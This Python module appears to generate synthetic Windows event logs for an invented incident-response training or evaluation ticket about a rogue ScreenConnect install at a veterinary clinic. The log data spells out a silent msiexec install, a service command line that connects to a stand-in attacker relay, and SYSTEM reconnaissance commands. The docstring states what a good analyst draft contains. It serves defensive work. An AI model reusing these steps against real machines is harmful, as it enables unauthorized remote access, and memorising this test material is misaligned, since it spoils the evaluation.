"""T-003: remote-access tool installed from a browser download.

Story (all invented):
  Pinecrest Veterinary Clinic is an 8-person clinic in Columbus, Ohio,
  managed by the MSP Copperline Managed Services. Copperline supports the
  clinic remotely with its own RMM agent, TidePool, which runs on every PC.

  On Monday 14 Dec 2026 at 9:12 a.m. Eastern, Tasha Greene at the front
  desk runs "Pinecrest_Invoice_Portal.ClientSetup.exe" from her Downloads
  folder; Edge is its parent. It installs a ScreenConnect client service
  (event 7045) that runs as LocalSystem and points at a relay server,
  relay.helpdesk-portal.example.com, on a hosting-provider IP. Fourteen
  minutes later a remote session starts and runs reconnaissance commands as
  SYSTEM: whoami, systeminfo, the local administrators group, local users.
  Nothing shows the activity spreading to other PCs.

  How Tasha came to download it (a phone call, an email) is not in any log.
  The partner does a lot of remote support, so "is this your tool?" is a
  fair question, but their own tool is TidePool, visible in the logs, and
  this install came from a browser download with an unusual parent. Under
  the matrix that means escalating to Tactical Response in parallel, not
  waiting for the answer. The partner asks the SOC not to isolate the front
  desk PC: that decision belongs to Tactical Response, so a good draft
  passes the request on and promises nothing.
"""

from __future__ import annotations

import random
from datetime import timedelta

from partner_desk.synth import Org, User, _event_time, ip_info, noise_day, utc, windows_event, workdays

TICKET_ID = "T-003"
SOURCES = ("windows_security", "windows_system")

WINDOW_START = utc(2026, 12, 10, 0, 0)
WINDOW_END = utc(2026, 12, 14, 15, 0)

# Facts the ticket's SOC finding refers to. Keep these in sync with data/tickets/T-003.json.
USER = "tasha.greene"
HOST = "PVC-FD-02"
INSTALLER = r"C:\Users\tasha.greene\Downloads\Pinecrest_Invoice_Portal.ClientSetup.exe"
SERVICE_NAME = "ScreenConnect Client (5c1e8f2a9b7d4e60)"
SC_DIR = r"C:\Program Files (x86)\ScreenConnect Client (5c1e8f2a9b7d4e60)"
RELAY_HOST = "relay.helpdesk-portal.example.com"
RELAY_IP = "203.0.113.88"
RELAY_PORT = 8041
DOWNLOAD_RUN = utc(2026, 12, 14, 14, 12, 31)     # 9:12 a.m. Eastern
SERVICE_INSTALLED = utc(2026, 12, 14, 14, 13, 9)
SESSION_START = utc(2026, 12, 14, 14, 27, 40)

RMM_AGENT = r"C:\Program Files\TidePool\Agent\TidePoolAgent.exe"   # the partner's own RMM

IP_INTEL = {
    "198.51.100.170": ip_info("Columbus", "Ohio", "US", 64507, "Scioto Business Internet", ["business"],
                              "Pinecrest Veterinary Clinic office connection."),
    "198.51.100.180": ip_info("Columbus", "Ohio", "US", 64508, "Buckeye Mobile", ["mobile"]),
    RELAY_IP: ip_info("Frankfurt", "Hesse", "DE", 64509, "Coldharbor Hosting", ["hosting"],
                      "Virtual server hosting provider. No prior connections from this client."),
}


def build_org() -> Org:
    d = "pinecrestvet.example.com"
    users = [
        User(f"ellen.marsh@{d}", "Ellen Marsh", "PVC-OFFICE-01", "Practice owner and veterinarian"),
        User(f"raj.patel@{d}", "Raj Patel", "PVC-EXAM-01", "Veterinarian"),
        User(f"jo.whitaker@{d}", "Jo Whitaker", "PVC-EXAM-02", "Veterinary technician"),
        User(f"sofia.mendes@{d}", "Sofia Mendes", "PVC-EXAM-03", "Veterinary technician"),
        User(f"kai.robinson@{d}", "Kai Robinson", "PVC-FD-01", "Receptionist"),
        User(f"{USER}@{d}", "Tasha Greene", HOST, "Receptionist"),
        User(f"maria.lopez@{d}", "Maria Lopez", "PVC-OFFICE-02", "Practice manager"),
        User(f"devon.hart@{d}", "Devon Hart", "PVC-EXAM-04", "Kennel assistant"),
    ]
    return Org(
        name="Pinecrest Veterinary Clinic",
        domain=d,
        tenant_id="c3a19e57-82f4-4d6b-a0e2-5b7d9c1f3e28",
        utc_offset_hours=-5,
        office_ip="198.51.100.170",
        mobile_ips=["198.51.100.180"],
        users=users,
        ip_intel=IP_INTEL,
    )


def _sys(when, host: str, event_id: int, data: dict) -> dict:
    return windows_event(when, event_id, host, data, channel="System")


def _system_noise(rng: random.Random, org: Org, day) -> list[dict]:
    """Boot-time service starts on every PC, including the partner's RMM agent, plus the odd update."""
    events = []
    for u in org.users:
        boot = org.local_to_utc(day, rng.uniform(7.2, 7.9)) + timedelta(seconds=rng.randint(0, 59))
        for i, (name, display) in enumerate([("TidePoolAgent", "TidePool Agent"),
                                              ("wuauserv", "Windows Update"),
                                              ("Spooler", "Print Spooler")]):
            events.append(_sys(boot + timedelta(seconds=5 + i * rng.randint(2, 9)), u.host, 7036,
                               {"param1": display, "param2": "running", "ServiceName": name}))
        if rng.random() < 0.3:
            when = org.local_to_utc(day, rng.uniform(12, 16))
            events.append(_sys(when, u.host, 7036, {"param1": "Windows Modules Installer", "param2": "running",
                                                   "ServiceName": "TrustedInstaller"}))
            events.append(_sys(when + timedelta(minutes=rng.randint(3, 12)), u.host, 7036,
                               {"param1": "Windows Modules Installer", "param2": "stopped",
                                "ServiceName": "TrustedInstaller"}))
    return events


def _rmm_noise(rng: random.Random, org: Org, day) -> list[dict]:
    """The partner's RMM agent running its daily patch scan on each PC."""
    out = []
    for u in org.users:
        out.append(windows_event(org.local_to_utc(day, rng.uniform(10, 15)) + timedelta(seconds=rng.randint(0, 59)),
                                 4688, u.host, {"SubjectUserName": f"{u.host}$", "SubjectDomainName": "WORKGROUP",
                                                "NewProcessName": r"C:\Program Files\TidePool\Agent\TidePoolScan.exe",
                                                "ParentProcessName": RMM_AGENT,
                                                "CommandLine": '"TidePoolScan.exe" --patch-scan --quiet'}))
    return out


def generate(rng: random.Random) -> dict[str, list[dict]]:
    org = build_org()
    logs: dict[str, list[dict]] = {s: [] for s in SOURCES}

    for day in workdays(WINDOW_START, WINDOW_END):
        logs["windows_security"].extend(noise_day(rng, org, day, WINDOW_START, WINDOW_END)["windows_security"])
        logs["windows_security"].extend(_rmm_noise(rng, org, day))
        logs["windows_system"].extend(_system_noise(rng, org, day))

    tasha = org.user(USER)
    system = {"SubjectUserName": f"{HOST}$", "SubjectDomainName": "WORKGROUP"}
    sec = logs["windows_security"]

    # --- The install -------------------------------------------------------
    sec.append(windows_event(DOWNLOAD_RUN, 4688, HOST, {
        "SubjectUserName": USER, "SubjectDomainName": "AzureAD", "NewProcessName": INSTALLER,
        "ParentProcessName": r"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe",
        "CommandLine": f'"{INSTALLER}"'}))
    sec.append(windows_event(DOWNLOAD_RUN + timedelta(seconds=13), 4688, HOST, {
        "SubjectUserName": USER, "SubjectDomainName": "AzureAD", "NewProcessName": r"C:\Windows\System32\msiexec.exe",
        "ParentProcessName": INSTALLER,
        "CommandLine": r'msiexec.exe /i "C:\Users\tasha.greene\AppData\Local\Temp\ScreenConnect\25.4.12.9331\setup.msi" /qn'}))
    image_path = (f'"{SC_DIR}\\ScreenConnect.ClientService.exe" "?e=Access&y=Guest&h={RELAY_HOST}&p={RELAY_PORT}'
                  '&s=7f3b2c91-4d6e-4a58-9b1f-e2c0a7d3f845&k=BgIAAACkAABSU0ExAAgAAAEAAQ"')
    logs["windows_system"].append(_sys(SERVICE_INSTALLED, HOST, 7045, {
        "ServiceName": SERVICE_NAME, "ImagePath": image_path, "ServiceType": "user mode service",
        "StartType": "auto start", "AccountName": "LocalSystem"}))
    logs["windows_system"].append(_sys(SERVICE_INSTALLED + timedelta(seconds=2), HOST, 7036,
                                       {"param1": SERVICE_NAME, "param2": "running",
                                        "ServiceName": "ScreenConnect Client (5c1e8f2a9b7d4e60)"}))
    sec.append(windows_event(SERVICE_INSTALLED + timedelta(seconds=3), 4688, HOST, {
        **system, "NewProcessName": f"{SC_DIR}\\ScreenConnect.ClientService.exe",
        "ParentProcessName": r"C:\Windows\System32\services.exe", "CommandLine": image_path}))
    sec.append(windows_event(SERVICE_INSTALLED + timedelta(seconds=6), 5156, HOST, {
        "Application": r"\device\harddiskvolume3\program files (x86)\screenconnect client (5c1e8f2a9b7d4e60)\screenconnect.clientservice.exe",
        "Direction": "Outbound",
        "DestAddress": RELAY_IP, "DestPort": RELAY_PORT, "Protocol": 6}))

    # --- The remote session ------------------------------------------------
    sec.append(windows_event(SESSION_START, 4688, HOST, {
        **system, "NewProcessName": f"{SC_DIR}\\ScreenConnect.WindowsClient.exe",
        "ParentProcessName": f"{SC_DIR}\\ScreenConnect.ClientService.exe",
        "CommandLine": f'"{SC_DIR}\\ScreenConnect.WindowsClient.exe" "RunRole" "a91c6e" "User"'}))
    when = SESSION_START + timedelta(minutes=1, seconds=25)
    for cmd in ("whoami /all", "systeminfo", "net localgroup administrators", "net user"):
        sec.append(windows_event(when, 4688, HOST, {
            **system, "NewProcessName": r"C:\Windows\System32\cmd.exe",
            "ParentProcessName": f"{SC_DIR}\\ScreenConnect.ClientService.exe", "CommandLine": f'cmd.exe /c {cmd}'}))
        when += timedelta(seconds=rng.randint(20, 75))

    for source in SOURCES:
        logs[source] = [e for e in logs[source] if WINDOW_START <= _event_time(e) < WINDOW_END]
    return logs
